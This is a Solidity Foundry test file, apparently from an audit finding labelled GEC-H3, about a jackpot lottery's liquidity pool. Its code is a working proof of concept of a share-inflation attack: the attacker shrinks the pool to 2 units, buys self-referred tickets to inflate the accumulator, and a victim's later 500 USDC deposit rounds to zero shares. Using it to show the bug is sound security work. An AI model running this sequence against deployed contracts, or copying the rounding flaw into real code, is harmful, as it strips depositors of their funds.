// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import "forge-std/Test.sol";
import {Jackpot} from "../../contracts/Jackpot.sol";
import {JackpotLPManager} from "../../contracts/JackpotLPManager.sol";
import {JackpotTicketNFT} from "../../contracts/JackpotTicketNFT.sol";
import {GuaranteedMinimumPayoutCalculator} from "../../contracts/GuaranteedMinimumPayoutCalculator.sol";
import {ScaledEntropyProvider} from "../../contracts/ScaledEntropyProvider.sol";
import {EntropyMock} from "../../contracts/mocks/EntropyMock.sol";
import {USDCMock} from "../../contracts/mocks/USDCMock.sol";
import {IJackpot} from "../../contracts/interfaces/IJackpot.sol";
import {IJackpotLPManager} from "../../contracts/interfaces/IJackpotLPManager.sol";
import {IJackpotTicketNFT} from "../../contracts/interfaces/IJackpotTicketNFT.sol";
import {IScaledEntropyProvider} from "../../contracts/interfaces/IScaledEntropyProvider.sol";
import {IPayoutCalculator} from "../../contracts/interfaces/IPayoutCalculator.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// GEC-H3: the sole LP shrinks lpPoolTotal to 2 units, buys self-referred tickets so that
/// lpEarnings/lpPoolTotal is huge, inflating drawingAccumulator. A later honest deposit
/// below acc/1e18 converts to 0 shares and is captured by the attacker's 2 shares.
contract GEC_H3_Test is Test {
    Jackpot jp; JackpotLPManager lpm; JackpotTicketNFT nft; GuaranteedMinimumPayoutCalculator calc;
    ScaledEntropyProvider sep; EntropyMock em; USDCMock usdc;

    address attacker = address(0xA77AC);
    address victim = address(0xB0B);
    uint64 seq;
    // unique-ticket enumerator state (5-subset of 1..30)
    uint8[5] cur;
    uint256 bbCursor;

    uint256 constant N_TICKETS = 2000;     // 2,000 USDC of tickets
    uint256 constant VICTIM_DEPOSIT = 500e6;

    function _deploy(address seeder, uint256 seed) internal {
        usdc = new USDCMock(1e30, "USDC", "USDC");
        em = new EntropyMock(1);
        sep = new ScaledEntropyProvider(address(em), address(0xBEEF));
        jp = new Jackpot(86400, 30, 5, 3e17, 2e17, 65e15, 5e16, 1e16, 1e6, 1e6, 5, 1000000);
        lpm = new JackpotLPManager(IJackpot(address(jp)));
        nft = new JackpotTicketNFT(IJackpot(address(jp)));
        bool[12] memory tiers; uint256[12] memory w;
        for (uint i = 2; i < 12; i++) tiers[i] = true;
        w[11] = 5e17; w[10]=1e17; w[9]=1e17; w[8]=1e17; w[7]=5e16; w[6]=5e16; w[5]=5e16; w[4]=5e16;
        calc = new GuaranteedMinimumPayoutCalculator(IJackpot(address(jp)), 1e6, 2e17, tiers, w);
        jp.initialize(IERC20(address(usdc)), IJackpotLPManager(address(lpm)), IJackpotTicketNFT(address(nft)), IScaledEntropyProvider(address(sep)), IPayoutCalculator(address(calc)));
        jp.initializeLPDeposits(1e15);
        usdc.transfer(attacker, 1_000_000e6);
        usdc.transfer(victim, 1_000_000e6);
        vm.prank(attacker); usdc.approve(address(jp), type(uint256).max);
        vm.prank(victim); usdc.approve(address(jp), type(uint256).max);
        vm.prank(seeder); jp.lpDeposit(seed);
        jp.initializeJackpot(block.timestamp + 100);
        cur = [1, 2, 3, 4, 5]; bbCursor = 0; seq = 0;
    }

    receive() external payable {}

    function _settle() internal {
        vm.warp(jp.getDrawingState(jp.currentDrawingId()).drawingTime + 1);
        vm.deal(address(this), 10 ether);
        jp.runJackpot{value: 1 ether}();
        seq++;
        em.triggerCallback(seq, address(0xBEEF), keccak256(abi.encode("r", seq)));
    }

    function _nextCombo() internal {
        // advance lexicographic 5-subset of {1..30}
        int256 i = 4;
        while (i >= 0 && cur[uint256(i)] == 30 - (4 - uint256(i))) i--;
        require(i >= 0, "exhausted");
        cur[uint256(i)]++;
        for (uint256 k = uint256(i) + 1; k < 5; k++) cur[k] = cur[k - 1] + 1;
    }

    /// Unique tickets only (no dups -> prizePool is not topped up).
    function _uniqueTickets(uint256 n) internal returns (IJackpot.Ticket[] memory t) {
        uint8 bbm = jp.getDrawingState(jp.currentDrawingId()).bonusballMax;
        t = new IJackpot.Ticket[](n);
        for (uint256 i = 0; i < n; i++) {
            uint8[] memory nums = new uint8[](5);
            for (uint256 j = 0; j < 5; j++) nums[j] = cur[j];
            t[i] = IJackpot.Ticket(nums, uint8(1 + bbCursor));
            bbCursor++;
            if (bbCursor == bbm) { bbCursor = 0; _nextCombo(); }
        }
    }

    function _buy(address buyer, uint256 total, bool selfRefer) internal {
        address[] memory refs = new address[](selfRefer ? 1 : 0);
        uint256[] memory split = new uint256[](selfRefer ? 1 : 0);
        if (selfRefer) { refs[0] = buyer; split[0] = 1e18; }
        uint256 left = total;
        while (left > 0) {
            uint256 b = left > 250 ? 250 : left;
            IJackpot.Ticket[] memory t = _uniqueTickets(b);
            vm.prank(buyer);
            jp.buyTickets(t, buyer, refs, split, bytes32(0));
            left -= b;
        }
    }

    function _shares(address who) internal view returns (uint256) {
        return lpm.getLpInfo(who).consolidatedShares;
    }

    /// Steps 1-3 of the attack: returns acc[2] after the inflation drawing.
    function _inflate() internal returns (uint256 acc2) {
        _deploy(attacker, 10e6);                    // attacker is the only LP: 10 USDC seed in drawing 0
        // Drawing 1: attacker queues withdrawal of all but 2 shares (minted at acc=1e18 -> 1e7 shares)
        vm.prank(attacker); jp.initiateWithdraw(10e6 - 2);
        _settle();                                  // drawing 1 -> 2
        assertEq(lpm.getLPDrawingState(2).lpPoolTotal, 2, "pool shrunk to 2 units");
        assertEq(jp.getDrawingState(2).prizePool, 1, "prize pool 1 unit, ticket sales still open");
        vm.prank(attacker); jp.finalizeWithdraw();
        // Drawing 2: 2,000 unique tickets, self-referred (6.5% comes back)
        _buy(attacker, N_TICKETS, true);
        _settle();                                  // drawing 2 -> 3
        vm.prank(attacker); jp.claimReferralFees();
        acc2 = lpm.getDrawingAccumulator(2);
    }

    function test_attack_inflatedAccumulatorZeroesLaterDeposit() public {
        uint256 a0 = 1_000_000e6; // attacker starting balance (set in _deploy)
        uint256 acc2 = _inflate();
        emit log_named_uint("acc[2]", acc2);
        assertGt(acc2, 9e26, "accumulator inflated ~9.26e8x");

        // Drawing 3: honest LP deposits 500 USDC (no min-shares / slippage parameter exists)
        vm.prank(victim); jp.lpDeposit(VICTIM_DEPOSIT);
        _settle();                                  // drawing 3 -> 4; deposit priced at acc[3]
        uint256 acc3 = lpm.getDrawingAccumulator(3);
        emit log_named_uint("acc[3]", acc3);
        assertGt(acc3 / 1e18, VICTIM_DEPOSIT, "1 share now costs more than the deposit");

        JackpotLPManager.LPValueBreakdown memory vb = lpm.getLPValueBreakdown(victim);
        emit log_named_uint("victim active value", vb.activeDeposits);
        assertEq(vb.activeDeposits, 0, "victim deposit valued at 0");
        vm.prank(victim);
        vm.expectRevert(); // InsufficientShares: the 500 USDC consolidated to 0 shares
        jp.initiateWithdraw(1);
        assertEq(_shares(victim), 0);
        assertEq(lpm.getLpInfo(victim).lastDeposit.amount * 1e18 / acc3, 0, "pending deposit converts to 0 shares");

        // Drawing 4: attacker exits with its 2 shares
        assertEq(_shares(attacker), 2);
        vm.prank(attacker); jp.initiateWithdraw(2);
        _settle();                                  // drawing 4 -> 5
        vm.prank(attacker); jp.finalizeWithdraw();

        uint256 a1 = usdc.balanceOf(attacker);
        int256 net = int256(a1) - int256(a0);
        emit log_named_int("attacker net USDC (cost)", net);
        emit log_named_uint("victim loss", VICTIM_DEPOSIT);
        emit log_named_uint("orphaned USDC left in lpPoolTotal (drawing 5)", lpm.getLPDrawingState(5).lpPoolTotal);
        // attacker cost = protocol fee on its own ticket revenue (~1%) + gas; far below victim loss
        assertLt(uint256(-net), 20e6, "attacker cost < 20 USDC");
        // victim's 500 USDC is unrecoverable: no shares, nothing claimable, stays orphaned in the pool
        assertEq(usdc.balanceOf(victim), 1_000_000e6 - VICTIM_DEPOSIT);
        assertEq(lpm.getLPValueBreakdown(victim).claimableWithdrawals, 0);
        assertGe(lpm.getLPDrawingState(5).lpPoolTotal, VICTIM_DEPOSIT, "victim funds stranded with no owner");
        // NOTE: attacker does NOT capture the deposit: acc[4] == acc[3] because the orphaned
        // capital is in both numerator and denominator, so the 2 shares are worth only their own value.
        assertEq(lpm.getDrawingAccumulator(4), acc3);
    }

    /// Larger deposits lose up to acc/1e18 to rounding (here 5,000 USDC -> 5 shares).
    function test_attack_largerDepositLosesRemainder() public {
        uint256 acc2 = _inflate();
        uint256 dep = 5_000e6;
        vm.prank(victim); jp.lpDeposit(dep);
        _settle();
        uint256 acc3 = lpm.getDrawingAccumulator(3);
        JackpotLPManager.LPValueBreakdown memory vb = lpm.getLPValueBreakdown(victim);
        emit log_named_uint("acc[3]/1e18 (USDC per share)", acc3 / 1e18);
        emit log_named_uint("victim 5,000 USDC deposit now worth", vb.activeDeposits);
        emit log_named_uint("victim loss", dep - vb.activeDeposits);
        assertEq(acc2, acc3);
        assertGt(dep - vb.activeDeposits, 300e6, "loses > 300 USDC to rounding");
    }

    /// Control: same 500 USDC deposit into a normal pool (100k USDC of LP, same 2,000 tickets sold)
    function test_control_normalPoolGivesFairShares() public {
        _deploy(attacker, 100_000e6);
        _settle(); // drawing 1 -> 2, pool intact
        _buy(attacker, N_TICKETS, true);
        _settle(); // drawing 2 -> 3
        emit log_named_uint("acc[2] (normal)", lpm.getDrawingAccumulator(2));
        vm.prank(victim); jp.lpDeposit(VICTIM_DEPOSIT);
        _settle(); // drawing 3 -> 4
        JackpotLPManager.LPValueBreakdown memory vb = lpm.getLPValueBreakdown(victim);
        emit log_named_uint("victim active value (normal)", vb.activeDeposits);
        assertApproxEqAbs(vb.activeDeposits, VICTIM_DEPOSIT, 2, "fair shares in a normal pool");
        assertGt(_shares(victim) + (lpm.getLpInfo(victim).lastDeposit.amount * 1e18 / lpm.getDrawingAccumulator(3)), 0);
    }
}
